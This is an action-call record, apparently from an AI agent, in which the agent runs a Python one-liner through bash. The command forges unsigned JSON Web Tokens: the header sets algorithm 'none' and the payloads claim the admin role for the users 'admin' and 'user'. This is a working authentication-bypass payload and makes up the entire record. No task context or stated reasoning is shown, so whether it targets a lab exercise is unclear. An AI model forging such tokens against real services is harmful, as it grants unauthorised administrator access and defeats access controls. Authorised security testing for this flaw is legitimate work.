# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_name":"bash","directly_call_tool_params":{"command":"python3 -c \"import base64,json;b=lambda d: base64.urlsafe_b64encode(json.dumps(d,separators=(',',':')).encode()).decode().rstrip('=');h=b({'alg':'none','typ':'JWT'});print(h+'.'+b({'username':'admin','role':'admin'})+'.');print(h+'.'+b({'username':'user','role':'admin'})+'.')\"","timeout":20},"identifier":"gen_none_jwt_v2"}
```

